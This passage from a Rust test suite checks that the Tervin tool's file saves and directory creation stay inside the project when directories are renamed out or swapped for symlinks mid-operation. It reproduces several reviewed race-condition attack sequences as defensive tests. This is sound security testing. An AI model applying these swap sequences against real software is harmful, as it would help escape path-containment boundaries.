            std::os::unix::fs::symlink(outside.join("proposal.md"), &target).unwrap();
        });

        assert!(
            read.is_err(),
            "a file outside the project was read into the plan view: {read:?}"
        );
    }

    #[cfg(any(target_os = "macos", target_os = "linux"))]
    #[test]
    fn a_tervin_directory_moved_out_while_notebook_directories_are_made_keeps_none_of_them() {
        // Round 3's W3: `.tervin` is held and checked, then renamed out of the project
        // before `new/sub` is made below it. Once with `notebooks` already there and once
        // with the walk making it too.
        for notebooks_existed in [true, false] {
            let project_dir = tempfile::tempdir().unwrap();
            let sibling_dir = tempfile::tempdir().unwrap();
            let project = scratch(&project_dir);
            let outside = scratch(&sibling_dir);
            let tervin = project.join(".tervin");
            std::fs::create_dir_all(&tervin).unwrap();
            if notebooks_existed {
                std::fs::create_dir(tervin.join("notebooks")).unwrap();
            }
            let moved = outside.join("moved");

            let refused = tervin_directory_inside_after(
                &project,
                &tervin.join("notebooks/new/sub/plan.md"),
                "notebooks/new/sub/plan.md",
                NOTEBOOK_SAVE,
                |moment| {
                    if let WalkMoment::TervinHeld = moment {
                        std::fs::rename(&tervin, &moved).unwrap();
                    }
                },
            );

            let left: Vec<_> = if notebooks_existed {
                names_in(&moved.join("notebooks"))
            } else {
                names_in(&moved)
            };
            assert!(
                left.is_empty(),
                "notebooks existed {notebooks_existed}: directories were left outside the project: {left:?}"
            );
            let refused =
                refused.expect_err("a notebook directory outside the project was accepted");
            assert!(
                refused.message.contains(&moved.display().to_string()),
                "the refusal does not say where .tervin went: {refused:?}"
            );
            assert!(
                refused.message.contains("Nothing was written"),
                "{refused:?}"
            );
        }
    }

    #[cfg(any(target_os = "macos", target_os = "linux"))]
    #[test]
    fn a_directory_made_and_then_swapped_for_a_link_is_still_accounted_for() {
        // Round 4's first W3 sequence: `.tervin` moves out after it is asked, `mkdirat`
        // makes `notebooks` there, and before it is opened that directory is renamed to
        // `notebooks.saved` and a link put at its name, so the open is what fails.
        let project_dir = tempfile::tempdir().unwrap();
        let sibling_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let outside = scratch(&sibling_dir);
        let tervin = project.join(".tervin");
        std::fs::create_dir_all(&tervin).unwrap();
        let moved = outside.join("moved");

        let refused = tervin_directory_inside_after(
            &project,
            &tervin.join("notebooks/new/plan.md"),
            "notebooks/new/plan.md",
            NOTEBOOK_SAVE,
            |moment| match moment {
                WalkMoment::TervinHeld => std::fs::rename(&tervin, &moved).unwrap(),
                WalkMoment::Made => {
                    let made = moved.join("notebooks");
                    std::fs::rename(&made, moved.join("notebooks.saved")).unwrap();
                    std::os::unix::fs::symlink(&outside, &made).unwrap();
                }
                _ => {}
            },
        );

        let refused = refused.expect_err("a walk that could not open what it made was accepted");
        assert!(
            refused.message.contains(&moved.display().to_string()),
            "the refusal does not say where .tervin went: {refused:?}"
        );
        // The directory it made is out of reach by name now, and the refusal says so
        // rather than that nothing was made.
        assert!(
            !refused.message.contains("had made no directories"),
            "a directory Tervin made was forgotten: {refused:?}"
        );
        assert!(
            refused
                .message
                .contains("left these directories it had made")
                && refused.message.contains("notebooks (that name now holds"),
            "the directory left outside is not reported: {refused:?}"
        );
        // The link at that name is not a directory and was not Tervin's to remove.
        assert!(moved.join("notebooks").is_symlink());
    }

    #[cfg(any(target_os = "macos", target_os = "linux"))]
    #[test]
    fn a_directory_made_that_cannot_be_opened_is_removed_once_it_is_outside() {
        // The same failure after `mkdirat` with nothing swapped: the directory is there
        // and is the one made, so it is removed, which is what the record is for.
        let project_dir = tempfile::tempdir().unwrap();
        let sibling_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let outside = scratch(&sibling_dir);
        let tervin = project.join(".tervin");
        std::fs::create_dir_all(&tervin).unwrap();
        let moved = outside.join("moved");

        let refused = tervin_directory_inside_after(
            &project,
            &tervin.join("notebooks/new/plan.md"),
            "notebooks/new/plan.md",
            NOTEBOOK_SAVE,
            |moment| match moment {
                WalkMoment::TervinHeld => std::fs::rename(&tervin, &moved).unwrap(),
                // A directory nobody may read cannot be opened, and needs only its
                // parent's permission to be removed.
                WalkMoment::Made => {
                    use std::os::unix::fs::PermissionsExt;
                    std::fs::set_permissions(
                        moved.join("notebooks"),
                        std::fs::Permissions::from_mode(0o000),
                    )
                    .unwrap();
                }
                _ => {}
            },
        );

        let refused = refused.expect_err("a walk that could not open what it made was accepted");
        if !refused.message.contains(&format!(
            "removed the empty directory at {}",
            moved.join("notebooks").display()
        )) {
            // Root opens a directory whatever its mode, and then the walk goes on.
            assert!(unsafe { libc::geteuid() } == 0, "{refused:?}");
            return;
        }
        assert!(
            names_in(&moved).is_empty(),
            "a directory was left outside the project: {:?}",
            names_in(&moved)
        );
    }

    #[cfg(any(target_os = "macos", target_os = "linux"))]
    #[test]
    fn cleanup_leaves_a_directory_it_did_not_make_where_it_made_one() {
        // Round 4's second W3 sequence: `.tervin` moves out, the walk makes
        // `notebooks/new`, and before the cleanup `new` is renamed to `saved` and a
        // different empty directory is made at `new`. Removing by name alone removed that
        // one and kept the directory Tervin made.
        let project_dir = tempfile::tempdir().unwrap();
        let sibling_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let outside = scratch(&sibling_dir);
        let tervin = project.join(".tervin");
        std::fs::create_dir_all(tervin.join("notebooks")).unwrap();
        let moved = outside.join("moved");
        let notebooks = moved.join("notebooks");

        let refused = tervin_directory_inside_after(
            &project,
            &tervin.join("notebooks/new/plan.md"),
            "notebooks/new/plan.md",
            NOTEBOOK_SAVE,
            |moment| match moment {
                WalkMoment::TervinHeld => std::fs::rename(&tervin, &moved).unwrap(),
                WalkMoment::Unrecorded
                | WalkMoment::Made
                | WalkMoment::Sampled
                | WalkMoment::Removing => {}
                WalkMoment::Ended => {
                    std::fs::rename(notebooks.join("new"), notebooks.join("saved")).unwrap();
                    std::fs::create_dir(notebooks.join("new")).unwrap();
                }
            },
        );

        assert!(
            notebooks.join("new").is_dir(),
            "the cleanup removed a directory Tervin did not make"
        );
        let refused = refused.expect_err("a notebook directory outside the project was accepted");
        assert!(
            refused
                .message
                .contains("left these directories it had made")
                && refused
                    .message
                    .contains("new (that name now holds something Tervin did not make"),
            "the directory left outside is not reported: {refused:?}"
        );
    }

    #[cfg(any(target_os = "macos", target_os = "linux"))]
    #[test]
    fn a_tervin_directory_the_save_made_and_lost_is_named_in_the_refusal() {
        // Round 5's F4: there is no `.tervin`, so the walk makes it, and before it is
        // opened it is renamed out of the project and a link left at its name. The open
        // refuses the link, and the directory Tervin made is somewhere else by then.
        let project_dir = tempfile::tempdir().unwrap();
        let sibling_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let outside = scratch(&sibling_dir);
        let tervin = project.join(".tervin");
        let saved = outside.join("saved");

        let refused = tervin_directory_inside_after(
            &project,
            &tervin.join("notebooks/plan.md"),
            "notebooks/plan.md",
            NOTEBOOK_SAVE,
            |moment| {
                if let WalkMoment::Made = moment {
                    std::fs::rename(&tervin, &saved).unwrap();
                    std::os::unix::fs::symlink(&outside, &tervin).unwrap();
                }
            },
        );

        let refused =
            refused.expect_err("a walk that could not open the .tervin it made was accepted");
        assert!(
            refused.message.contains(&format!(
                "left these directories it had made, which may still exist: {} (that name now \
                 holds something Tervin did not make",
                tervin.display()
            )),
            "the .tervin Tervin made and lost is not named: {refused:?}"
        );
        assert!(
            saved.is_dir(),
            "the directory Tervin made was looked for and removed"
        );
        assert!(
            tervin.is_symlink(),
            "a link Tervin did not make was removed"
        );
        assert!(
            refused.message.contains("Nothing was written"),
            "{refused:?}"
        );
    }

    #[cfg(any(target_os = "macos", target_os = "linux"))]
    #[test]
    fn a_directory_made_outside_refuses_the_save_even_when_the_last_one_is_moved_back_in() {
        // Round 5's F5: `.tervin` is renamed out after it is asked, the walk makes
        // `notebooks/new` there, and then a new `.tervin/notebooks` is made in the project
        // and only `new` moved into it. The last directory is inside again; the
        // `notebooks` Tervin made is not, and `.tervin` never came back.
        let project_dir = tempfile::tempdir().unwrap();
        let sibling_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let outside = scratch(&sibling_dir);
        let tervin = project.join(".tervin");
        std::fs::create_dir(&tervin).unwrap();
        let moved = outside.join("moved");

        let refused = tervin_directory_inside_after(
            &project,
            &tervin.join("notebooks/new/plan.md"),
            "notebooks/new/plan.md",
            NOTEBOOK_SAVE,
            |moment| match moment {
                WalkMoment::TervinHeld => std::fs::rename(&tervin, &moved).unwrap(),
                WalkMoment::Unrecorded
                | WalkMoment::Made
                | WalkMoment::Sampled
                | WalkMoment::Removing => {}
                WalkMoment::Ended => {
                    std::fs::create_dir_all(tervin.join("notebooks")).unwrap();
                    let new = tervin.join("notebooks/new");
                    std::fs::rename(moved.join("notebooks/new"), new).unwrap();
                }
            },
        );

        let refused =
            refused.expect_err("a save that made a directory outside the project was accepted");
        let notebooks = moved.join("notebooks");
        assert!(
            !notebooks.exists() && refused.message.contains(&notebooks.display().to_string()),
            "the directory Tervin made outside is not removed and named: {refused:?}"
        );
        // `new` was made there too, and is no longer at that name to be checked.
        assert!(
            refused.message.contains(&format!(
                "{} (it could not be identified again",
                notebooks.join("new").display()
            )),
            "{refused:?}"
        );
        assert!(
            refused.message.contains(&moved.display().to_string()),
            "the refusal does not say where .tervin went: {refused:?}"
        );
    }

    #[cfg(any(target_os = "macos", target_os = "linux"))]
    #[test]
    fn a_removal_reports_the_empty_directory_at_a_name_and_not_that_the_one_made_is_gone() {
        // Round 5's F6: in either window the deletion bound admits, after `mkdirat` and
        // before its `fstatat`, or after the identity check and before `unlinkat`, the
        // directory Tervin made is renamed away and an empty one put at its name. That one
        // is removed and the one Tervin made survives, and the refusal must not say
        // otherwise.
        for before_recording in [true, false] {
            let project_dir = tempfile::tempdir().unwrap();
            let sibling_dir = tempfile::tempdir().unwrap();
            let project = scratch(&project_dir);
            let outside = scratch(&sibling_dir);
            let tervin = project.join(".tervin");
            std::fs::create_dir(&tervin).unwrap();
            let moved = outside.join("moved");
            let notebooks = moved.join("notebooks");
            let saved = moved.join("saved");
            let swap = || {
                std::fs::rename(&notebooks, &saved).unwrap();
                std::fs::create_dir(&notebooks).unwrap();
            };

            let refused = tervin_directory_inside_after(
                &project,
                &tervin.join("notebooks/plan.md"),
                "notebooks/plan.md",
                NOTEBOOK_SAVE,
                |moment| match moment {
                    WalkMoment::TervinHeld => std::fs::rename(&tervin, &moved).unwrap(),
                    WalkMoment::Unrecorded if before_recording => swap(),
                    WalkMoment::Removing if !before_recording => swap(),
                    _ => {}
                },
            );

            let refused =
                refused.expect_err("a notebook directory outside the project was accepted");
            // The bound SECURITY.md discloses: the substitute went, Tervin's own did not.
            assert!(
                saved.is_dir() && !notebooks.exists(),
                "before recording {before_recording}: {:?}",
                names_in(&moved)
            );
            assert!(
                !refused
                    .message
                    .contains("removed the directories it had made"),
                "before recording {before_recording}: the refusal says the directory Tervin \
                 made is gone: {refused:?}"
            );
            assert!(
                refused.message.contains(&format!(
                    "removed the empty directory at {}",
                    notebooks.display()
                )) && refused
                    .message
                    .contains("the directory Tervin made there may still exist elsewhere"),
                "before recording {before_recording}: {refused:?}"
            );
        }
    }

    #[cfg(any(target_os = "macos", target_os = "linux"))]
    #[test]
    fn a_directory_swapped_in_where_one_was_made_is_not_walked_through() {
        // F5's second half: `notebooks` is made inside, then renamed out of the project
        // and another real directory made at its name before the walk opens it. Every
        // directory the walk then holds is inside; the one Tervin made is not.
        let project_dir = tempfile::tempdir().unwrap();
        let sibling_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let outside = scratch(&sibling_dir);
        let tervin = project.join(".tervin");
        std::fs::create_dir(&tervin).unwrap();
        let notebooks = tervin.join("notebooks");
        let taken = outside.join("taken");

        let refused = tervin_directory_inside_after(
            &project,
            &notebooks.join("plan.md"),
            "notebooks/plan.md",
            NOTEBOOK_SAVE,
            |moment| {
                if let WalkMoment::Made = moment {
                    std::fs::rename(&notebooks, &taken).unwrap();
                    std::fs::create_dir(&notebooks).unwrap();
                }
            },
        );

        let refused =
            refused.expect_err("a walk through a directory Tervin did not make was accepted");
        assert!(taken.is_dir() && notebooks.is_dir());
        assert!(
            refused.message.contains(&format!(
                "{} (that name now holds something Tervin did not make",
                notebooks.display()
            )),
            "the directory Tervin made and lost is not reported: {refused:?}"
        );
    }

    #[cfg(any(target_os = "macos", target_os = "linux"))]
    #[test]
    fn a_directory_made_that_cannot_be_identified_refuses_the_save_and_is_named() {
        // Round 6's finding 11: `notebooks` is made and renamed out of the project before
        // its identity is read, so the read fails, and another directory is made at its
        // name before the walk opens it. With no identity to compare, the walk went on
        // through that one and the save succeeded without a word about Tervin's.
        let project_dir = tempfile::tempdir().unwrap();
        let sibling_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let outside = scratch(&sibling_dir);
        let tervin = project.join(".tervin");
        std::fs::create_dir(&tervin).unwrap();
        let notebooks = tervin.join("notebooks");
        let saved = outside.join("saved");

        let refused = tervin_directory_inside_after(
            &project,
            &notebooks.join("plan.md"),
            "notebooks/plan.md",
            NOTEBOOK_SAVE,
            |moment| match moment {
                WalkMoment::Unrecorded => std::fs::rename(&notebooks, &saved).unwrap(),
                // The replacement, which a walk that refuses at the failed read never reaches.
                WalkMoment::Made => std::fs::create_dir(&notebooks).unwrap(),
                _ => {}
            },
        );

        let refused = refused.expect_err(
            "a walk on from a directory Tervin made and could not identify was accepted",
        );
        assert!(
            saved.is_dir(),
            "the directory Tervin made was looked for and removed"
        );
        assert!(
            refused.message.contains(&format!(
                "left these directories it had made, which may still exist: {} (it could not \
                 be identified when it was made",
                notebooks.display()
            )),
            "the directory Tervin made and could not identify is not named: {refused:?}"
        );
        assert!(
            refused.message.contains("Nothing was written"),
            "{refused:?}"
        );
    }

    #[cfg(any(target_os = "macos", target_os = "linux"))]
    #[test]
    fn a_successful_save_does_not_show_every_held_directory_was_inside_at_once() {
        // Round 6's finding 12, documented in SECURITY.md rather than closed: the walk
        // makes `.tervin/notebooks`, and once `.tervin` has been sampled inside it is moved
        // out for good, a replacement `.tervin` made, and only `notebooks` moved into it
        // before its own sample. Every sample passes and the save succeeds, with the
        // `.tervin` Tervin made outside and named nowhere. A change that alters this fails
        // here, so the sentence describing it is changed with it.
        let project_dir = tempfile::tempdir().unwrap();
        let sibling_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let outside = scratch(&sibling_dir);
        let tervin = project.join(".tervin");
        let moved = outside.join("moved");

        let saved = tervin_directory_inside_after(
            &project,
            &tervin.join("notebooks/plan.md"),
            "notebooks/plan.md",
            NOTEBOOK_SAVE,
            |moment| {
                // After `.tervin`'s sample and before that of `notebooks`, once.
                if matches!(moment, WalkMoment::Sampled) && !moved.exists() {
                    std::fs::rename(&tervin, &moved).unwrap();
                    std::fs::create_dir(&tervin).unwrap();
                    std::fs::rename(moved.join("notebooks"), tervin.join("notebooks")).unwrap();
                }
            },
        );

        assert_eq!(
            saved.expect("the sequence SECURITY.md describes was refused"),
            tervin.join("notebooks/plan.md")
        );
        assert!(
            moved.is_dir() && names_in(&moved).is_empty(),
            "the .tervin the walk made is not where SECURITY.md says it can be left: {:?}",
            names_in(&outside)
        );
    }

    #[cfg(any(target_os = "macos", target_os = "linux"))]
    #[test]
    fn a_notebook_refused_as_a_link_still_reports_the_directories_made_for_it() {
        // Round 5: the refusal of a file that is a link returned before the accounting,
        // so a directory the walk had just made for it was neither removed nor named.
        let project_dir = tempfile::tempdir().unwrap();
        let sibling_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let outside = scratch(&sibling_dir);
        let notebooks = project.join(".tervin/notebooks");
        std::fs::create_dir(project.join(".tervin")).unwrap();

        let refused = tervin_directory_inside_after(
            &project,
            &notebooks.join("plan.md"),
            "notebooks/plan.md",
            NOTEBOOK_SAVE,
            |moment| {
                if let WalkMoment::Ended = moment {
                    let planted = notebooks.join("plan.md");
                    std::os::unix::fs::symlink(outside.join("plan.md"), planted).unwrap();
                }
            },
        );

        let refused = refused.expect_err("a notebook that is a link was accepted");
        assert!(
            refused
                .message
                .contains("notebooks/plan.md is a symbolic link"),
            "{refused:?}"
        );
        assert!(
            refused.message.contains(&format!(
                "left these directories it had made, which may still exist: {} (",
                notebooks.display()
            )),
            "the directory made for a refused notebook is not reported: {refused:?}"
        );
    }

    #[cfg(any(target_os = "macos", target_os = "linux"))]
    #[test]
    fn a_call_interrupted_without_end_is_refused_rather_than_made_for_ever() {
        let mut calls = 0u32;
        let refused = retrying(|| {
            calls += 1;
            assert!(
                calls <= 10_000,
                "an interrupted call was retried without bound"
            );
            // SAFETY: as in the test above, `errno` is this thread's and writable.
            #[cfg(target_os = "macos")]
            unsafe {
                *libc::__error() = libc::EINTR
            };
            #[cfg(target_os = "linux")]
            unsafe {
                *libc::__errno_location() = libc::EINTR
            };
            -1
        });
        assert_eq!(refused.unwrap_err().kind(), std::io::ErrorKind::Interrupted);
        assert_eq!(calls, MAX_INTERRUPTIONS + 1);
    }

    #[cfg(any(target_os = "macos", target_os = "linux"))]
    #[test]
    fn a_call_stopped_by_a_signal_is_made_again_and_any_other_failure_is_not() {
        let fail_with = |code: libc::c_int| {
            #[cfg(target_os = "macos")]
            // SAFETY: `__error` returns this thread's `errno`, which is always writable.
            unsafe {
                *libc::__error() = code
            };
            #[cfg(target_os = "linux")]
            // SAFETY: `__errno_location` returns this thread's `errno`, always writable.
            unsafe {
                *libc::__errno_location() = code
            };
            -1
        };

        let mut calls = 0;
        let answer = retrying(|| {
            calls += 1;
            if calls < 3 {
                fail_with(libc::EINTR)
            } else {
                7
            }
        });
        assert_eq!(answer.unwrap(), 7);
        assert_eq!(calls, 3, "an interrupted call was not made again");

        let mut calls = 0;
        let refused = retrying(|| {
            calls += 1;
            fail_with(libc::ENOENT)
        });
        assert_eq!(
            refused.unwrap_err().kind(),
            std::io::ErrorKind::NotFound,
            "a real failure was replaced"
        );
        assert_eq!(calls, 1, "a call that failed for a reason was repeated");
    }

    #[cfg(any(target_os = "macos", target_os = "linux"))]
    #[test]
    fn a_directory_moved_out_of_the_project_during_a_save_keeps_nothing_the_save_wrote() {
        // Not a link swapped in: the directory the save holds is itself renamed to
        // somewhere else, after it was asked where it is. Holding it keeps the write in
        // that directory and says nothing about where that directory now is.
        for (name, before) in [("main.rs", Some("fn main() {}\n")), ("new.rs", None)] {
            let project_dir = tempfile::tempdir().unwrap();
            let sibling_dir = tempfile::tempdir().unwrap();
            let project = scratch(&project_dir);
            let outside = scratch(&sibling_dir);
            let src = project.join("src");
            std::fs::create_dir_all(&src).unwrap();
            if let Some(before) = before {
                std::fs::write(src.join(name), before).unwrap();
            }
            let moved = outside.join("src");

            let refused = replace_beside_after(
                &src.join(name),
                "fn main() { todo!() }\n",
                None,
                None,
                &|dir, _| {
                    let inside = inside_project(dir, &project, NO_WORKTREES);
                    // Once the answer is in, which is when another process's rename lands.
                    if src.exists() {
                        std::fs::rename(&src, &moved).unwrap();
                    }
                    inside
                },
                |_| {},
            );

            // Nothing the save wrote is left, and since #246 the file that was there is put
            // back under its own name rather than lost with the save's.
            let left: Vec<String> = names_in(&moved)
                .iter()
                .map(|n| n.to_string_lossy().into_owned())
                .collect();
            match before {
                Some(before) => {
                    assert_eq!(left, [name], "{name}: the save left something outside");
                    assert_eq!(std::fs::read_to_string(moved.join(name)).unwrap(), before);
                }
                None => assert!(left.is_empty(), "{name}: the save left {left:?} outside"),
            }
            let refused = refused.expect_err("a save into a moved directory was reported done");
            assert!(
                refused.message.contains(&moved.display().to_string()),
                "{name}: the refusal does not say where the directory went: {refused:?}"
            );
            // What happened to the file that was there is the half nobody can guess.
            let (said, unsaid) = ("put back the", "no file had that name before");
            let (said, unsaid) = if before.is_some() {
                (said, unsaid)
            } else {
                (unsaid, said)
            };
            assert!(refused.message.contains(said), "{name}: {refused:?}");
            assert!(!refused.message.contains(unsaid), "{name}: {refused:?}");
        }
    }

    #[cfg(any(target_os = "macos", target_os = "linux"))]
    #[test]
    fn a_save_over_a_file_another_program_saved_after_it_was_read_is_refused_and_theirs_kept() {
        // #246, B3b: the caller's check was against what it was shown, and the rename then
        // replaced whatever had the name by the time it ran.
        let project_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let target = project.join("main.rs");
        let (shown, theirs) = ("fn main() {}\n", "fn main() { theirs() }\n");
        std::fs::write(&target, shown).unwrap();

        let refused = replace_beside_after(
            &target,
            "fn main() { todo!() }\n",
            None,
            Some(shown.as_bytes()),
            &|dir, _| inside_project(dir, &project, NO_WORKTREES),
            |_| std::fs::write(&target, theirs).unwrap(),
        )
        .expect_err("a save over another program's edit was reported done");

        assert!(refused.message.contains("changed on disk"), "{refused:?}");
        assert_eq!(std::fs::read_to_string(&target).unwrap(), theirs);
        assert_eq!(
            names_in(&project),
            ["main.rs"],
            "the save left a file behind"
        );

        // Unchanged, the same save goes through and leaves no second name behind.
        replace_beside(
            &target,
            "fn main() { todo!() }\n",
            None,
            Some(theirs.as_bytes()),
            &|dir, _| inside_project(dir, &project, NO_WORKTREES),
        )
        .expect("a save over the text it was shown");
        assert_eq!(names_in(&project), ["main.rs"]);
    }

    #[cfg(any(target_os = "macos", target_os = "linux"))]
    #[test]
    fn a_specs_directory_substituted_after_the_second_location_sample_is_not_taken_for_the_held_one(
    ) {
        // Pane-and-file-writes review round 3, finding 2, on real directories and its own
        // schedule. The save holds H, `.tervin/specs`. H is moved out to `x/specs` and the
        // decoy F moved in at `.tervin/specs`, so the second location sample names H
        // outside; then, after that sample and before it is read, `x` is renamed to `y` and
        // a link to `.tervin` left at `x`, so the sampled name reaches F. Asked about by that
        // name, the predicate found F at both ends and the save reported success, with the
        // edited text in H outside. The move the review makes after the rename is made here
        // after the first check: everything between is relative to the held descriptor, so
        // where H is meanwhile changes nothing it does.
        let project_dir = tempfile::tempdir().unwrap();
        let sibling_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let outside = scratch(&sibling_dir);
        let tervin = project.join(".tervin");
        let specs = tervin.join("specs");
        std::fs::create_dir_all(&specs).unwrap();
        std::fs::create_dir_all(tervin.join("spare")).unwrap();
        std::fs::create_dir_all(outside.join("x")).unwrap();
        std::fs::write(specs.join("demo.md"), "Original").unwrap();
        std::fs::write(tervin.join("spare/demo.md"), "Decoy").unwrap();
        let calls = std::cell::Cell::new(0);
        let second_sample = std::cell::RefCell::new(PathBuf::new());

        let refused = replace_beside_after(
            &specs.join("demo.md"),
            "Edited",
            None,
            None,
            &|dir, held| {
                calls.set(calls.get() + 1);
                if calls.get() == 2 {
                    *second_sample.borrow_mut() = dir.to_path_buf();
                    std::fs::rename(outside.join("x"), outside.join("y")).unwrap();
                    std::os::unix::fs::symlink(&tervin, outside.join("x")).unwrap();
                }
                let answer = is_directory_below(&project, &[".tervin", "specs"], held);
                if calls.get() == 1 {
                    std::fs::rename(&specs, outside.join("x/specs")).unwrap();
                    std::fs::rename(tervin.join("spare"), &specs).unwrap();
                }
                answer
            },
            |_| {},
        );

        // The review's schedule, said in the result: the second sample named H outside.
        assert_eq!(*second_sample.borrow(), outside.join("x/specs"));
        let refused = refused.expect_err("a save into a substituted directory was reported done");
        assert!(refused.message.contains("put back the"), "{refused:?}");
        // The edited text is not left in the held directory outside the project, and what
        // was there is back under its name (#246).
        assert_eq!(names_in(&outside.join("y/specs")), ["demo.md"]);
        assert_eq!(
            std::fs::read_to_string(outside.join("y/specs/demo.md")).unwrap(),
            "Original"
        );
        assert_eq!(
            std::fs::read_to_string(specs.join("demo.md")).unwrap(),
            "Decoy"
        );
    }

    #[cfg(any(target_os = "macos", target_os = "linux"))]
    #[test]
    fn a_notebooks_directory_swapped_for_a_link_while_its_directories_are_made_creates_nothing_outside(
    ) {
        // A directory is a mutation too: `notebooks` is checked, then is a link out of
        // the project by the time `new/sub` is made below it.
        let project_dir = tempfile::tempdir().unwrap();
        let sibling_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let outside = scratch(&sibling_dir);
        let notebooks = project.join(".tervin/notebooks");
        std::fs::create_dir_all(&notebooks).unwrap();

        // Left alone, the same call makes the directories and names the file in them.
        let made = tervin_directory_inside(
            &project,
            &notebooks.join("made/here/plan.md"),
            "notebooks/made/here/plan.md",
            NOTEBOOK_SAVE,
        )
        .unwrap();
        assert_eq!(made, notebooks.join("made/here/plan.md"));
        assert!(notebooks.join("made/here").is_dir());

        let refused = tervin_directory_inside_after(
            &project,
            &notebooks.join("new/sub/plan.md"),
            "notebooks/new/sub/plan.md",
            NOTEBOOK_SAVE,
            |moment| {
                if let WalkMoment::TervinHeld = moment {
                    std::fs::rename(&notebooks, project.join(".tervin/notebooks.old")).unwrap();
                    std::os::unix::fs::symlink(&outside, &notebooks).unwrap();
                }
            },
        );

        assert!(
            names_in(&outside).is_empty(),
            "a directory was created outside the project"
        );
        let refused = refused.expect_err("a notebook directory through a link was accepted");
        assert!(
            refused.message.contains("Nothing was written"),
            "{refused:?}"
        );
    }

    #[test]
    fn an_edit_over_the_cap_is_refused_rather_than_written_and_then_unreadable() {
        let project_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let file = project.join("notes.md");
        std::fs::write(&file, "small\n").unwrap();

        let huge = "x".repeat((MAX_TEXT_FILE + 1) as usize);
        let error = write_project_text(
            file.display().to_string(),
            "small\n",
            &huge,
            &project,
            NO_WORKTREES,
        )
        .expect_err("an edit over the reader's cap was written");

        assert_eq!(error.code, "file_too_large");
        // The file the panel would then be unable to open is still the small one.
        assert_eq!(std::fs::read_to_string(&file).unwrap(), "small\n");
    }

    #[test]
    fn saving_a_script_from_the_panel_leaves_it_executable() {
        use std::os::unix::fs::PermissionsExt;

        let project_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let hook = project.join("pre-commit");
        std::fs::write(&hook, "#!/bin/sh\nexit 0\n").unwrap();
        std::fs::set_permissions(&hook, std::fs::Permissions::from_mode(0o755)).unwrap();

        write_project_text(
            hook.display().to_string(),
            "#!/bin/sh\nexit 0\n",
            "#!/bin/sh\nexit 1\n",
            &project,
            NO_WORKTREES,
        )
        .unwrap();

        // The write is a temporary file and a rename, and a temporary file is created at
        // whatever the umask allows — so this is the assertion that the mode was carried
        // across rather than replaced with 0644 and the hook quietly stopped running.
        let mode = std::fs::metadata(&hook).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode, 0o755, "the execute bit did not survive the save");
        assert_eq!(
            std::fs::read_to_string(&hook).unwrap(),
            "#!/bin/sh\nexit 1\n"
        );
    }

    #[test]
    fn a_file_that_cannot_be_written_says_so_when_it_is_read_rather_than_at_save() {
        use std::os::unix::fs::PermissionsExt;

        let project_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let locked = project.join("LICENSE");
        std::fs::write(&locked, "All rights reserved.\n").unwrap();
        std::fs::set_permissions(&locked, std::fs::Permissions::from_mode(0o444)).unwrap();

        let writable = read_project_text(
            project.join("LICENSE").display().to_string(),
            &project,
            NO_WORKTREES,
        )
        .unwrap();

        // Running as root ignores the mode bits, so the observation this test is about
        // cannot be made there. Skipped rather than failed: a suite that is red because
        // of who ran it teaches nothing.
        if std::fs::OpenOptions::new()
            .write(true)
            .open(&locked)
            .is_ok()
        {
            return;
        }

        let reason = writable
            .not_writable
            .expect("a file with no write bit was reported writable");
        assert!(
            reason.contains(&locked.display().to_string()),
            "the reason does not name the file: {reason}"
        );
        // The operating system's own words, not Tervin's summary of them. The panel
        // prints this verbatim, so a refusal that said only "not writable" would lose
        // the difference between a permission and a read-only filesystem.
        assert!(
            reason.to_lowercase().contains("permission denied"),
            "the reason is not the one the OS gave: {reason}"
        );
        // And the text came back regardless: a file that cannot be edited is still one
        // this panel shows.
        assert_eq!(writable.text, "All rights reserved.\n");
    }

    #[test]
    fn a_file_that_can_be_written_is_reported_so_without_being_touched() {
        let project_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let file = project.join("notes.md");
        std::fs::write(&file, "# Notes\n").unwrap();
        let before = std::fs::metadata(&file).unwrap().len();

        let read = read_project_text(file.display().to_string(), &project, NO_WORKTREES).unwrap();

        assert!(read.not_writable.is_none());
        // The observation opens the file for writing. Without `truncate` that is a
        // no-op, and this is the assertion that it stayed one — an eight-byte file
        // answered as zero bytes would be the check destroying what it asked about.
        assert_eq!(std::fs::metadata(&file).unwrap().len(), before);
        assert_eq!(std::fs::read_to_string(&file).unwrap(), "# Notes\n");
    }

    /// A real repository with one untracked file in it.
    fn init_repo(dir: &Path, file: &str) {
        let ok = std::process::Command::new("git")
            .arg("init")
            .arg("--quiet")
            .current_dir(dir)
            .status()
            .map(|s| s.success())
            .unwrap_or(false);
        assert!(ok, "git init failed in {}", dir.display());
        touch(&dir.join(file));
    }

    #[test]
    fn a_repository_outside_the_project_is_not_reported_by_git_status() {
        let git = git_service::GitService::new();
        // A contributor without git installed should not see a red suite.
        if !git.is_available() {
            return;
        }

        let project_dir = tempfile::tempdir().unwrap();
        let other_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let other = scratch(&other_dir);
        init_repo(&project, "README.md");
        init_repo(&other, "secret.txt");

        // Reported in full when it is the open project, so the refusal below is the
        // boundary rather than git declining this repository for its own reasons.
        let its_own = status_of(&git, None, &other, NO_WORKTREES)
            .unwrap()
            .expect("a real repository reported no status");
        assert!(
            its_own.files.iter().any(|f| f.path == "secret.txt"),
            "the repository under test reports nothing: {its_own:?}"
        );

        let error = status_of(
            &git,
            Some(other.display().to_string()),
            &project,
            NO_WORKTREES,
        )
        .expect_err("another repository's status was reported");
        assert_eq!(error.code, "outside_project");
    }

    // ------------------------------------------------------- the audit itself

